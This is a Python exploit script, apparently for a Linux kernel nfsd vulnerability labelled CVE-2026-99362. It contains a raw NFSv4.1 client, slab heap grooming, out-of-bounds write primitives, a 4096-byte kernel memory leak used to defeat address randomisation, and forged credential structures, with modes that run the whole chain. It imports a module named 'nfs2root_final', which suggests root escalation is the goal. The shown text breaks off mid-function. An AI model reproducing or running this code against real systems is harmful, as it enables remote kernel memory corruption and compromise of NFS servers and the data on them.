#!/usr/bin/env python3
"""watch_agent.py -- the CVE-2026-99362 end-game with LEAK-ONLY decisions.

The only oracle value is the KASLR slide (one number, from /proc/kallsyms or
kcore).  Every other decision -- which slot is the page-end slot, which chunk
is which, whether the conn landed, which layout landed where -- is taken from
the 4096-byte OOB read produced by replaying an armed DRC slot, i.e. a live
read of [Succ+0x47, Succ+0x47+4096).

Modes
  survey N [groom]   instrument: how often is the physical page after the
                     victim's kmalloc-96 slot page a kmalloc-64 page holding
                     OUR 14-gid group_infos (kcore used as ground truth,
                     no OOB write: safe to run many times)
  leak               leak-only tail discovery + arm + blob + win_base vote
  run                the whole chain (free G, conn hunt, free T/S/A, OPEN
                     reclaim, preflight from blob, close(X))

Offsets are the ones measured in experiments/SPEC2.md, tail_emp.py and
chain_fable.py (5.10.0-46-cloud-amd64, nfsd.ko without RANDSTRUCT).
"""
import argparse
import collections
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import nfs2root_final as F                                       # noqa: E402
from kcore import KCore                                          # noqa: E402

SLOT = 0x60
CHUNK = 0x40
XPT_USERS = 0x1E0
GROUP_INFO = 0xFFFFFE0000000008
KTEXT = 0xFFFF_FFFF_8100_0000
OFF_CUMH, OFF_SH = 0x9CDC0, 0x10753D1
HLO, HHI = F.HLO, F.HHI
MODLO, MODHI = F.MODLO, F.MODHI
MARKSEQ = 0x00532700
PRIME_UID = 4242
DATALEN = 4096
REPLAY_CACHE = 11002                 # nfserr_replay_cache
OP_BIND_CONN, OP_RECLAIM_COMPLETE = 41, 58
POISON1, POISON2 = 0xdead000000000100, 0xdead000000000122
CACHETHIS, INITIALIZED, CACHED, INUSE = 0x02, 0x04, 0x08, 0x01

STATUS = {0: "OK", 10001: "BADHANDLE", 10008: "NOMEM", 10018: "INVAL",
          10022: "STALE", 10025: "BAD_SESSION", 10026: "BADSLOT",
          10027: "BAD_SEQID", 10043: "TOO_MANY_OPS", 10058: "REP_TOO_BIG",
          10063: "SEQ_MISORDERED", 10067: "CONN_NOT_BOUND",
          10074: "JUKEBOX", 10076: "SEQ_FALSE_RETRY",
          10085: "REP_TOO_BIG_TO_CACHE", 10090: "REQ_TOO_BIG",
          11002: "REPLAY_CACHE"}


# --------------------------------------------------------------------- utils
def L(msg=""):
    print(msg, flush=True)


def sname(st):
    if isinstance(st, str):
        return st
    return "%s/%s" % (st, STATUS.get(st, "?"))


def k64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def k32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def u16(b, o):
    return struct.unpack_from("<H", b, o)[0]


def canon(p):
    return HLO <= p < HHI


def is_mod(p):
    return MODLO <= p < MODHI


def arm_seqid(st):
    """sl_seqid that the OOB copy writes into Succ(w) for a store whose
    compound status is `st`.  Measured (SPEC2 1.4, aimed_inst1_facts.log):
    status 10067 = 0x00002753 -> the three bytes 27 53 00 land at Succ+1..+3,
    i.e. sl_seqid = bswap24(status) = 0x00532700.  status 0 -> 0."""
    if st is None:
        return 0
    return ((st & 0xFF) << 16) | (st & 0xFF00) | ((st >> 16) & 0xFF)


# --------------------------------------------------------------- RPC client
class RPC:
    """Tolerant NFSv4.1/TCP client (keeps the raw reply for the blob)."""

    def __init__(self, host, port, timeout=10):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.s.settimeout(25)
        self.xid = 0x50000000 + (os.getpid() & 0xFFF)
        self.full = b""

    def call(self, body, flavor=F.AUTH_NULL):
        self.xid += 1
        msg = F.rpc(self.xid, body, flavor)
        try:
            self.s.sendall(struct.pack(">I", 0x80000000 | len(msg)) + msg)
        except OSError as exc:
            raise RuntimeError("send: %r" % (exc,))
        d = self.recv()
        self.full = d or b""
        if not d or len(d) < 24:
            return None, b"", self.full
        if d[8:12] != b"\x00\x00\x00\x00":
            return "rpc_denied_%d" % struct.unpack(">I", d[8:12])[0], b"", d
        off = 20 + ((struct.unpack(">I", d[16:20])[0] + 3) // 4) * 4
        if off + 4 > len(d):
            return None, b"", d
        if F.u32(d, off) != 0:
            return "accept_stat_%d" % F.u32(d, off), b"", d
        return F.u32(d, off + 4), d[off + 4:], d

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4:
                return None
            n = struct.unpack(">I", h)[0]
            last = bool(n & 0x80000000)
            n &= 0x7FFFFFFF
            chunk = b""
            while len(chunk) < n:
                p = self.s.recv(n - len(chunk))
                if not p:
                    return None
                chunk += p
            data += chunk
        return data

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


class OutOfWindow(Exception):
    pass


class Win:
    """A 4096-byte live read of [base, base+4096).  Every decision about the
    watched page is taken from here; nothing else may be read."""

    def __init__(self, blob, base):
        self.blob = blob
        self.base = base
        self.end = base + len(blob)

    def has(self, addr, n=1):
        return self.base <= addr and addr + n <= self.end

    def read(self, addr, n):
        if not self.has(addr, n):
            raise OutOfWindow("%#x+%d outside [%#x,%#x)"
                              % (addr, n, self.base, self.end))
        o = addr - self.base
        return self.blob[o:o + n]

    def off(self, addr):
        return addr - self.base


# ------------------------------------------------------------ record parsing
def gi_try(raw, o, gid_bases, ngids=14):
    """Is raw[o:] the head of a 14-gid group_info of one of our sessions?"""
    if o + 8 + 4 * ngids > len(raw):
        return None
    usage, ng = struct.unpack_from("<iI", raw, o)
    if ng != ngids or not (0 < usage <= 0xFFFF):
        return None
    gids = struct.unpack_from("<%dI" % ngids, raw, o + 8)
    g0 = gids[0]
    for base, tag in gid_bases.items():
        if g0 < base:
            continue
        d = g0 - base
        if d % ngids:
            continue
        idx = d // ngids
        if idx > 60:
            continue
        if all(gids[k] == g0 + k for k in range(ngids)):
            return dict(o=o, usage=usage, ngroups=ng, base=base, tag=tag,
                        idx=idx, gids=list(gids))
    return None


def gi_scan(raw, gid_bases, ngids=14):
    """All 14-gid group_info heads anywhere in raw (leak-only, no oracle)."""
    out = []
    lim = len(raw) - 8 - 4 * ngids
    for o in range(0, max(0, lim)):
        # cheap prefilter: usage small, ngroups == 14
        if raw[o + 4] != ngids or raw[o + 5] != 0 or raw[o + 6] or raw[o + 7]:
            continue
        if not (0 < raw[o] <= 0xFF):
            continue
        r = gi_try(raw, o, gid_bases, ngids)
        if r:
            out.append(r)
    return out


def conn_rec(raw, o, strict=True):
    """nfsd4_conn-shaped 0x40 chunk at raw[o:]."""
    if o + CHUNK > len(raw):
        return None
    cb = k64(raw, o + 0x28)
    if not is_mod(cb):
        return None
    xp, ses = k64(raw, o + 0x10), k64(raw, o + 0x30)
    if not (canon(xp) and canon(ses)):
        return None
    if raw[o + 0x38] > 3:
        return None
    return dict(o=o, xp=xp, ses=ses, cb=cb,
                pers=k64(raw, o), persp=k64(raw, o + 8),
                nx=k64(raw, o + 0x18), pr=k64(raw, o + 0x20),
                flags=raw[o + 0x38], q0=k64(raw, o), q8=k64(raw, o + 8))


def slot_rec(raw, o):
    """nfsd4_slot-shaped 0x60 chunk at raw[o:]."""
    if o + SLOT > len(raw):
        return None
    gi = k64(raw, o + 0x10)
    if not (canon(gi) and gi % 8 == 0):
        return None
    fl = raw[o + 0x46]
    if fl & ~0x1F:
        return None
    dl = k32(raw, o + 0x40)
    if dl > 0x2000:
        return None
    return dict(o=o, seqid=k32(raw, o), status=k32(raw, o + 4),
                uid=k32(raw, o + 8), gid=k32(raw, o + 12), gi=gi,
                flavor=k32(raw, o + 0x18), rawp=k64(raw, o + 0x20),
                prin=k64(raw, o + 0x28), targ=k64(raw, o + 0x30),
                datalen=dl, opcnt=u16(raw, o + 0x44), flags=fl)


def page_report(img, start, stop, gid_bases, step=CHUNK):
    """Classify the kmalloc-64 chunks of one page image."""
    gis, conns, slots, other = [], [], [], 0
    o = start
    while o + step <= stop:
        g = gi_try(img, o, gid_bases)
        if g:
            gis.append(g)
        else:
            c = conn_rec(img, o)
            if c:
                conns.append(c)
            else:
                s = slot_rec(img, o)
                if s:
                    slots.append(s)
                else:
                    other += 1
        o += step
    return dict(gis=gis, conns=conns, slots=slots, other=other)


# ---------------------------------------------------------------- NFS channel
class Sess:
    """A session plus the leak-only bookkeeping of its 42 slots."""

    def __init__(self, sid, n, uid0, gid0, ngids, tag):
        self.sid = sid
        self.n = n
        self.uid0 = uid0
        self.gid0 = gid0
        self.ngids = ngids
        self.tag = tag
        self.seq = [None] * n        # last seqid a store consumed
        self.safe = [True] * n       # cred is free-path safe to replace
        self.hit = [False] * n       # answered 10076 (OOB-marked)
        self.succ = {}               # src -> dst (measured)
        self.pred = {}               # dst -> src
        self.armed = []              # [(writer idx, armed slot idx)]

    def idx_of_uid(self, uid):
        d = uid - self.uid0
        return d if 0 <= d < self.n else None


class Ch:
    def __init__(self, host, port, xcheck=False):
        self.host, self.port = host, port
        self.nf = RPC(host, port)
        self.socks = [self.nf]
        self.clid = self.exchange_id(self.nf)
        self.csa = {}
        self.open_seq = 0
        self.car_seq = 0
        self.gid_bases = {}          # base -> tag
        self.uid_next = 5000
        self.gid_next = 100
        self.stats = collections.Counter()
        self.xcheck = xcheck
        self.kc = KCore() if xcheck else None

    # -- primitives --------------------------------------------------------
    def new_sock(self):
        nf = RPC(self.host, self.port)
        self.socks.append(nf)
        return nf

    def exchange_id(self, nf):
        r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                     + F.p64(int.from_bytes(os.urandom(8), "big"))
                                     + F.opaque(b"wa-" + os.urandom(6).hex().encode())
                                     + F.p32(0) + F.p32(0) + F.p32(0)]))[1]
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("EXCHANGE_ID %s" % sname(st))
        return struct.unpack_from(">Q", r, ops[0][2])[0]

    def create_session(self, n, sock=None):
        sock = sock or self.nf
        self.csa[self.clid] = self.csa.get(self.clid, 0) + 1
        st, r, _ = sock.call(F.compound(b"", [F.create_session(
            self.clid, self.csa[self.clid], F.CACHED, n)]))
        st2, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("CREATE_SESSION(%d) %s" % (n, sname(st2)))
        o = ops[0][2]
        return r[o:o + 16]

    def carrier_seq(self):
        self.car_seq += 1
        return self.car_seq

    def reclaim(self, sid):
        st = self.nf.call(F.compound(b"", [F.sequence(sid, self.carrier_seq(),
                                                     0, 0),
                                           F.p32(OP_RECLAIM_COMPLETE)
                                           + F.p32(0)]))[0]
        return st

    def seq(self, sid, seqid, cachethis, slot, tag=b"", flavor=F.AUTH_NULL,
            sock=None):
        sock = sock or self.nf
        return sock.call(F.compound(tag, [F.sequence(sid, seqid, cachethis,
                                                     slot)]), flavor)[0]

    def destroy(self, sid, sock=None):
        """one-op DESTROY_SESSION: the free path runs in this request's
        context (no SEQUENCE in front)."""
        return (sock or self.nf).call(F.compound(b"", [F.p32(F.OP_DESTROY)
                                                      + sid]))[0]

    def bind_conn(self, sid, sock):
        body = F.p32(OP_BIND_CONN) + sid + F.p32(1) + F.p32(0)
        st, r, _ = sock.call(F.compound(b"", [body]))
        st2, ops = F.walk(r)
        return st2, (ops[0][1] if ops else None)

    # -- bookkeeping wrappers ---------------------------------------------
    def store(self, s, i, tag, sock=None):
        """One SEQUENCE store on slot i (cachethis=1).  Returns the status;
        consumes seqid s.seq[i]+1 when the kernel took the store path."""
        q = (s.seq[i] if s.seq[i] is not None else 0) + 1
        st = self.seq(s.sid, q, 1, i, tag, sock=sock)
        if st in (0, 10067, 11002):
            s.seq[i] = q
            s.safe[i] = True
        self.stats["store"] += 1
        return st

    def probe(self, s, i):
        """Is slot i in the "written by an OOB copy" replay state?

        The seqid the copy leaves behind is arm_seqid(status of the store):
        0x00532700 for a 10067 reply, 0 for a 0 reply (measured both).  Both
        candidates are safe: neither can equal sl_seqid+1 for a slot whose
        seqid is 0/1/2/0x532700."""
        for q in (MARKSEQ, 0):
            st = self.seq(s.sid, q, 1, i)
            self.stats["probe"] += 1
            if st == 10076:
                return st
        return st

    def replay(self, s, i, seqid):
        st = self.seq(s.sid, seqid, 1, i)
        blob = self.nf.full[-DATALEN:] if len(self.nf.full) >= DATALEN else None
        self.stats["replay"] += 1
        return st, blob

    @staticmethod
    def mark_tag(uid=0xFFFFFFFE, gid=0xFFFFFFFE, gi=0, taglen=21):
        """Page-safe (53-byte copy) and free-path safe (gi=0) discovery mark:
        the successor answers SEQ_FALSE_RETRY (uid mismatch) and its cred can
        still be released at session destruction."""
        t = bytearray(taglen)
        struct.pack_into("<I", t, 1, uid)
        struct.pack_into("<I", t, 5, gid)
        struct.pack_into("<Q", t, 9, gi)
        return bytes(t)

    @staticmethod
    def clean_tag(uid=0xFFFFFFFE):
        """Discovery mark that leaves the successor DESTROY-SAFE.

        The OOB copy starts 0x19 bytes before the successor, so tag[k] lands at
        Succ+7+k.  Writing uid/gid 0xFFFFFFFE (same_creds() then short-circuits
        on uid_eq, so a probe returns SEQ_FALSE_RETRY without dereferencing
        anything), cr_group_info = 0, cr_raw_principal = 0 and
        cr_principal = 0 makes the chunk releasable by free_svc_cred() whatever
        happens later.  32 bytes -> ~80-byte copy: still inside the slab page
        (0x19 + 0x40 = 0x59 padding) even for the last object of the page."""
        t = bytearray(21)
        struct.pack_into("<I", t, 1, uid)            # cr_uid  -> Succ+0x08
        struct.pack_into("<I", t, 5, uid)            # cr_gid  -> Succ+0x0c
        struct.pack_into("<Q", t, 9, 0)              # cr_group_info -> +0x10
        return bytes(t)

    @staticmethod
    def forge_tag(principal, uid=0x12345678, targ=0):
        t = bytearray(64)
        struct.pack_into("<I", t, 1, uid)
        struct.pack_into("<I", t, 5, 0)
        struct.pack_into("<Q", t, 9, 0)              # cr_group_info = 0
        struct.pack_into("<I", t, 0x11, 0)           # cr_flavor
        struct.pack_into("<Q", t, 0x19, 0)           # cr_raw_principal
        struct.pack_into("<Q", t, 0x21, principal)   # cr_principal
        struct.pack_into("<Q", t, 0x29, targ)
        struct.pack_into("<Q", t, 0x31, 0)
        struct.pack_into("<I", t, 57, 0)             # sl_datalen
        struct.pack_into("<H", t, 61, 1)             # sl_opcnt
        t[63] = 0x02 | 0x04 | 0x08
        return bytes(t)

    @staticmethod
    def disarm_tag():
        t = bytearray(64)
        struct.pack_into("<I", t, 1, 0xFFFFFFFE)
        struct.pack_into("<I", t, 5, 0xFFFFFFFE)
        struct.pack_into("<Q", t, 9, 0)              # gi = 0 -> kfree(NULL)
        struct.pack_into("<I", t, 0x11, 6)           # RPCSEC_GSS
        return bytes(t)

    # -- session lifecycle -------------------------------------------------
    def new_session(self, n, ngids=0, sock=None, uid0=None, gid0=None,
                    cachethis=1, prime=True):
        sid = self.create_session(n, sock)
        if uid0 is None:
            uid0 = PRIME_UID              # one uid for every primed slot: the
                                          # unix_gid cache then holds at most
                                          # one entry (it lives in kmalloc-96
                                          # and a blind mark would wreck it)
        if gid0 is None:
            gid0 = self.gid_next
            self.gid_next += max(n, 1) * max(ngids, 1) + 64
            if gid0 > 0xE0000000 or self.gid_next > 0xE0000000:
                self.gid_next = 100
        s = Sess(sid, n, uid0, gid0, ngids, ("%#x@%d" % (gid0, n)))
        if ngids:
            self.gid_bases[gid0] = "%#x" % gid0
        if prime:
            self.prime(s, cachethis)
        return s

    def prime(self, s, cachethis=1):
        """Distinct uid + ngids gids per slot, empty tag (no OOB copy)."""
        ok = 0
        for i in range(s.n):
            if s.ngids:
                gids = [s.gid0 + s.ngids * i + k for k in range(s.ngids)]
            else:
                gids = []
            F.CRED[0] = (s.uid0 + i, gids, b"w%04d" % admin_name(i))
            try:
                st = self.seq(s.sid, 1, cachethis, i, b"",
                              flavor=F.AUTH_UNIX)
            finally:
                F.CRED[0] = None
            if st == 0:
                s.seq[i] = 1
                ok += 1
        self.stats["prime"] += s.n
        return ok

    def open_name(self, name, opensess, opensid):
        self.open_seq += 1
        F.CRED[0] = (0, [], b"wa")
        try:
            st, r, _ = self.nf.call(F.compound(b"", [
                F.sequence(opensid, self.open_seq, 0, 0),
                F.p32(F.OP_PUTFH) + F.opaque(self.fh),
                F.open_fh(self.clid, name)]), F.AUTH_UNIX)
        finally:
            F.CRED[0] = None
        self.stats["open"] += 1
        return st

    # -- leak-only discovery ----------------------------------------------
    def discover_from(self, s, src, tag):
        """Store `tag` on src, return the one slot that became marked."""
        st = self.store(s, src, tag)
        new = []
        for k in range(s.n):
            if k == src or s.hit[k]:
                continue
            if self.probe(s, k) == 10076:
                s.hit[k] = True
                new.append(k)
        if len(new) == 1:
            s.succ[src] = new[0]
            s.pred[new[0]] = src
            s.safe[new[0]] = False       # cred = GROUP_INFO (unstoreable)
        return new, st


def admin_name(i):
    return i & 0xFFFF


# ==================================================================== survey
def c64_free_page(img):
    """Signature of a kmalloc-64 slab page whose objects are all free: the
    SLUB freepointer (hardened, non-canonical) sits at +0x20 of every chunk
    and everything else is zero."""
    n = 0
    for c in range(64):
        o = c * CHUNK
        q = img[o:o + CHUNK]
        if q[:0x20].count(0) == 0x20 and q[0x28:].count(0) == 0x18:
            v = k64(q, 0x20)
            if v and not canon(v) and v != 0xFFFFFFFFFFFFFFFF:
                n += 1
    return n


def page_kind_of(img, gid_bases):
    """('gi'|'conn'|'c64free'|'slot'|'zero'|'other', report)."""
    gis, conns, zeros = [], [], 0
    for c in range(64):
        o = c * CHUNK
        g = gi_try(img, o, gid_bases)
        if g:
            gis.append(g)
            continue
        cn = conn_rec(img, o)
        if cn:
            conns.append(cn)
            continue
        if img[o:o + CHUNK].count(0) == CHUNK:
            zeros += 1
    slots = []
    for j in range(42):
        r = slot_rec(img, j * SLOT)
        if r:
            slots.append(r)
    nfree = c64_free_page(img)
    rep = dict(gis=gis, conns=conns, slots=slots, zeros=zeros, c64=nfree,
               other=64 - len(gis) - len(conns) - zeros)
    if gis:
        return "gi", rep
    if conns:
        return "conn", rep
    if nfree >= 16:
        return "c64free", rep
    if len(slots) >= 4:
        return "slot", rep
    if zeros >= 32:
        return "zero", rep
    return "other", rep


def gi_run(img, gid_bases, step=CHUNK, span=0x1000):
    """longest run of consecutive live 14-gid chunks on a `step` grid."""
    run = cur = 0
    for o in range(0, span - step + 1, step):
        if gi_try(img, o, gid_bases):
            cur += 1
            run = max(run, cur)
        else:
            cur = 0
    return run


def mode_survey(a):
    import perm_inst1 as P
    ch = Ch(a.host, a.port)
    kc = KCore()
    ch.reclaim(ch.create_session(4))
    kinds = collections.Counter()
    agg = collections.Counter()
    rows = []
    for it in range(a.n):
        conns, pre = [], []
        t0 = time.time()
        try:
            if a.groom in ("gipre", "both"):
                for _ in range(a.ngi):
                    pre.append(ch.new_session(42, ngids=14))
            s = ch.new_session(42, ngids=14)
            if a.groom in ("vconn", "both"):
                for _ in range(a.nconn):
                    c = ch.new_sock()
                    ch.seq(s.sid, MARKSEQ + 2, 0, 1, sock=c)   # alloc_conn
                    conns.append(c)
            sess, _ = P.find_session(kc, s.sid)
            if not sess:
                rows.append(dict(it=it, err="session not found"))
                continue
            m = P.map_slots(kc, sess, 42)
            pages = collections.Counter(x["page"] for x in m)
            offs = sorted(x["off"] for x in m)
            row = dict(it=it, sid=s.sid.hex(), nsess=len(pre),
                       pages={("%#x" % p): c for p, c in pages.items()},
                       f60=0xF60 in offs, secs=round(time.time() - t0, 2))
            for pg, cnt in sorted(pages.items()):
                try:
                    img = kc.read(pg + 0x1000, 0x1000)
                except (ValueError, OSError) as exc:
                    row["n%#x" % pg] = "unreadable"
                    continue
                kind, rep = page_kind_of(img, ch.gid_bases)
                mine = [g for g in rep['gis'] if g['base'] == s.gid0]
                kinds[kind] += 1
                agg["pages"] += 1
                agg["kind:" + kind] += 1
                if mine:
                    agg["mine"] += 1
                run = gi_run(img, ch.gid_bases)
                # vote feasibility: slots of this page whose gi is in the next page
                anchors = [(x["off"], x["gi"] & ~0xFFF) for x in m
                           if x["page"] == pg and (x["gi"] & ~0xFFF) == pg + 0x1000]
                row["n%#x" % pg] = dict(
                    kind=kind, gi=len(rep['gis']), mine=len(mine),
                    conn=len(rep['conns']), c64=rep['c64'],
                    slot=len(rep['slots']), zero=rep['zeros'],
                    other=rep['other'], run=run,
                    anchors=[o for o, _ in anchors],
                    head=img[:0x30].hex())
                if anchors:
                    agg["anchor"] += 1
                if len(mine) >= 3 and anchors:
                    agg["usable"] += 1
            rows.append(row)
            L("[s%02d] %s pages=%s f60=%s %s" % (
                it, row["sid"][:16], row["pages"], row["f60"],
                {k: (v["kind"], "gi%d" % v["gi"], "mine%d" % v["mine"],
                     "cn%d" % v["conn"], "c64=%d" % v["c64"],
                     "anch=%s" % v["anchors"]) for k, v in row.items()
                 if k.startswith("n0x")}))
            L("      agg=%s" % dict(agg))
        except (OSError, RuntimeError) as exc:
            L("[s%02d] ABORT %r" % (it, exc))
            rows.append(dict(it=it, err=repr(exc)))
            break
        finally:
            for c in conns:
                c.close()
    L("")
    L("[survey] groom=%s n=%d kinds=%s agg=%s"
      % (a.groom, len(rows), dict(kinds), dict(agg)))
    with open(a.json, "w") as fh:
        json.dump(dict(groom=a.groom, rows=rows, kinds=dict(kinds),
                       agg=dict(agg)), fh, indent=1)
    return 0




# ==================================================== the leak-only window
def analyse_blob(blob, s, gid_bases):
    """Every decision about the armed slot's page and the page after it,
    computed from the 4096-byte OOB read alone.

    win_base (= the armed slot + 0x47) comes from one arithmetic identity that
    only uses the leak: a slot record visible in the blob carries
    cr_group_info = P (absolute) and its cr_uid identifies the slot index i;
    the same group_info (14 gids that encode the session's gid base and i) is
    visible in the blob at offset o.  Then P = win_base + o."""
    recs, j = [], 0
    while j <= 41:
        r = slot_rec(blob, 0x19 + SLOT * j)
        if not r:
            break
        recs.append(r)
        j += 1
    J = len(recs)
    allgi = gi_scan(blob, gid_bases)
    gis = [g for g in allgi if g["base"] == s.gid0]
    votes = collections.Counter()
    for r in recs:
        for g in gis:
            votes[r["gi"] - g["o"]] += 1
    out = dict(J=J, recs=recs, gis=allgi, ngi=len(allgi), mine=len(gis),
               votes={("%#x" % k): v for k, v in votes.items()},
               nvotes=len(recs) * len(gis), ok=False, why="")
    if not votes:
        out["why"] = ("no (slot cr_group_info, group_info offset) vote "
                      "(visible slots %d, group_infos seen %d, ours %d)"
                      % (J, len(allgi), len(gis)))
        return out
    # Candidate elimination.  A vote is P - o; wrong pairings land on
    # win_base + k*0x40 (group_info chunks are 0x40 apart), so the value is
    # pinned modulo 0xC0 by the "arm copy starts at off+0x47" 0x60 grid and
    # absolutely by the number of visible slot records J.
    cand = []
    for wb, n in votes.most_common():
        off = (wb - 0x47) & 0xFFF
        nxt = 0x1000 - off - 0x47
        nxtaddr = wb + nxt
        if off % SLOT or nxt < 0x59 or nxtaddr & 0xFFF:
            continue
        bad = [(g["o"], g["idx"]) for g in gis
               if (wb + g["o"]) % CHUNK or (g["o"] - nxt) % CHUNK
               or g["o"] < nxt or g["o"] >= nxt + 0x1000]
        if bad:
            continue
        j_ok = (0xF60 - SLOT * J) == off
        cand.append(dict(wb=wb, n=n, off=off, nxt=nxt, nxtaddr=nxtaddr,
                         j_ok=j_ok))
    if not cand:
        out["why"] = ("no candidate vote passes the 0x60 grid / 0x40 grid"
                      " (%d votes, %d group_infos ours)" % (len(votes), len(gis)))
        return out
    good = [c for c in cand if c["j_ok"]]
    pick = good[0] if good else cand[0]
    if not good:
        out["why2"] = "no candidate agrees with the J grid (gap in the page)"
    if pick["n"] < 2 and not pick["j_ok"]:
        out["why"] = "single vote %#x with a gapped page" % pick["wb"]
        return out
    wb, off, nxt, nxtaddr = (pick["wb"], pick["off"], pick["nxt"],
                             pick["nxtaddr"])
    j_ok, hits = pick["j_ok"], pick["n"]
    out["cand"] = [(("%#x" % c["wb"]), c["n"], c["j_ok"]) for c in cand[:4]]
    out.update(ok=True, wb=wb, off=off, nxt=nxt, nxtaddr=nxtaddr,
               votes_n=hits, votes_total=sum(votes.values()), j_ok=j_ok,
               cand=out.get("cand"))
    return out


def page_chunks(win, a, s, ch):
    """Per-chunk classification of the watched page, from the blob."""
    nxt, base = a["nxt"], a["wb"]
    out = []
    c = 0
    while True:
        addr = base + nxt + CHUNK * c
        if not win.has(addr, CHUNK):
            break
        o = addr - win.base
        g = gi_try(win.blob, o, ch.gid_bases)
        cn = None if g else conn_rec(win.blob, o)
        sl = None if (g or cn) else slot_rec(win.blob, o)
        out.append(dict(c=c, addr=addr, o=o, gi=g, conn=cn, slot=sl,
                        raw=win.blob[o:o + CHUNK]))
        c += 1
    return out


def pick_triple(chunks, s=None):
    """Three consecutive chunks that are live 14-gid group_infos of any of our
    sessions (those chunks are ours to free and their owner slots are dormant).
    Prefer a longer run."""
    best = None
    for i in range(len(chunks) - 2):
        w = chunks[i:i + 3]
        if not all(x["gi"] for x in w):
            continue
        run = 3
        k = i + 3
        while k < len(chunks) and chunks[k]["gi"]:
            run += 1
            k += 1
        if best is None or run > best[0]:
            best = (run, i)
    return None if not best else chunks[best[1]:best[1] + 3]


def arm_slot(ch, s, w, tag0=None):
    """Two stores on the writer w: corrupt_tag(4096) then short_tag.  Returns
    the seqid candidates the armed successor must answer to."""
    st1 = ch.store(s, w, F.corrupt_tag(DATALEN))
    st2 = ch.store(s, w, F.short_tag(GROUP_INFO))
    return st1, st2, [arm_seqid(st2), 0]


def replay_armed(ch, s, t, cands):
    last = None
    for q in cands:
        st, blob = ch.replay(s, t, q)
        last = (q, st, blob)
        if blob and len(blob) == DATALEN and st == REPLAY_CACHE:
            return q, st, blob
    return last


def disarm_all(ch, s, keep=()):
    """Store a gi=0 tag on every live writer so no slot is left holding a
    GROUP_INFO cred (a session destroy would then oops)."""
    for w, t in list(s.armed):
        if (w, t) in keep:
            continue
        if s.seq[w] is not None and s.safe[w]:
            st = ch.store(s, w, Ch.disarm_tag())
            s.armed.remove((w, t))
            s.safe[t] = True


def probe_marked(ch, s, skip=()):
    """Which slots answer 10076 to SEQ(k, MARKSEQ)?  (Replay path only, so
    this never stores and never frees a cred.)"""
    hits = []
    for k in range(s.n):
        if k in skip or s.hit[k]:
            continue
        if ch.probe(s, k) == 10076:
            s.hit[k] = True
            hits.append(k)
    return hits


def open_window(a, ch, s, log, tries=3):
    """Leak-only: find a writer whose physical successor is a slot of this
    session, arm it, read the 4096-byte window, and decide everything from the
    blob.  On refusal every armed slot is disarmed (gi := 0) so the session can
    die without exploding."""
    armed = s.armed
    tried = set()
    try:
        for att in range(tries):
            w = None
            for k in range(s.n):
                if (k in tried or k in s.succ or s.seq[k] is None
                        or not s.safe[k] or s.hit[k]):
                    continue
                w = k
                break
            if w is None:
                return dict(ok=False, why="no unmarked writer candidate")
            tried.add(w)
            # 21-byte mark: page-safe and (kmalloc-96 fp at +0x30) safe
            mst = ch.store(s, w, Ch.clean_tag())
            hits = probe_marked(ch, s, skip=(w,))
            log("   w=%d mark=%s -> marked slots %s" % (w, sname(mst), hits))
            if len(hits) != 1:
                log("   Succ(%d) is not a slot of this session -> next writer"
                    % w)
                continue
            t = hits[0]
            s.succ[w], s.pred[t] = t, w
            s.safe[t] = False
            st1, st2, cands = arm_slot(ch, s, w)
            q, rst, blob = replay_armed(ch, s, t, cands)
            log("   arm w=%d (seq %d,%d) st %s/%s ; replay t=%d seqid %s -> %s"
                % (w, s.seq[w] - 1, s.seq[w], sname(st1), sname(st2), t,
                   "%#x" % q if q is not None else "-", sname(rst)))
            armed.append((w, t))
            if not blob:
                disarm_all(ch, s, keep=[x for x in armed if x != (w, t)])
                continue
            an = analyse_blob(blob, s, ch.gid_bases)
            log("   blob %d bytes ; J=%d ; group_infos seen %d (ours %d) ;"
                " %d votes" % (len(blob), an["J"], an["ngi"], an["mine"],
                               an["nvotes"]))
            if not an["ok"]:
                log("   [!] leak-only analysis rejected: %s" % an["why"])
                ch.store(s, w, Ch.disarm_tag())          # t -> gi=0
                armed.remove((w, t))
                continue
            log("   win_base=%#x (t at page off %#x, votes %s, grid %s) ; next"
                " page at blob+%#x = %#x"
                % (an["wb"], an["off"], an["votes"], "ok" if an["j_ok"]
                   else "MISMATCH J=%d" % an["J"], an["nxt"], an["nxtaddr"]))
            if an["off"] > 0xEA0:
                log("   [!] only %#x bytes of the next page are visible"
                    " (t at %#x) -> next victim"
                    % (0x1000 - an["nxt"], an["off"]))
                ch.store(s, w, Ch.disarm_tag())
                armed.remove((w, t))
                continue
            an.update(blob=blob, win=Win(blob, an["wb"]), t=t,
                      t_off=an["off"], seqid=q, status=rst,
                      writer=[x[0] for x in armed])
            return an
        return dict(ok=False, why="no usable writer in %d tries" % tries)
    finally:
        if True:
            pass


# =================================================================== modes
def kc_truth(ch, sid, a):
    """Cross-check only (never a decision): kcore view of the same session."""
    try:
        import perm_inst1 as P
        kc = ch.kc
        sess, _ = P.find_session(kc, sid)
        if not sess:
            return dict(err="session not found in kcore")
        m = P.map_slots(kc, sess, 42)
        return dict(sess=sess, slots=[dict(i=i, addr=x["addr"], off=x["off"],
                                           seqid=x["seqid"], gi=x["gi"],
                                           datalen=x["datalen"],
                                           flags=x["flags"], uid=x["uid"])
                                      for i, x in enumerate(m)])
    except Exception as exc:
        return dict(err=repr(exc))


def kc_read(ch, addr, n):
    try:
        return ch.kc.read(addr, n)
    except Exception:
        return b""


def report_window(a, ch, s, log, xk=None):
    """Print the leak-only decisions and (if enabled) the kcore cross-check."""
    wp = page_chunks(a["win"], a, s, ch)
    gis = [x for x in wp if x["gi"]]
    conns = [x for x in wp if x["conn"]]
    mine = [x for x in gis if x["gi"]["base"] == s.gid0]
    trip = pick_triple(wp, s)
    log("   watched page: %d chunks visible ; gi=%d (ours=%d, run=%d) conn=%d"
        " slot-shaped=%d other=%d"
        % (len(wp), len(gis), len(mine),
           gi_run(a["win"].blob, ch.gid_bases, span=len(a["win"].blob)),
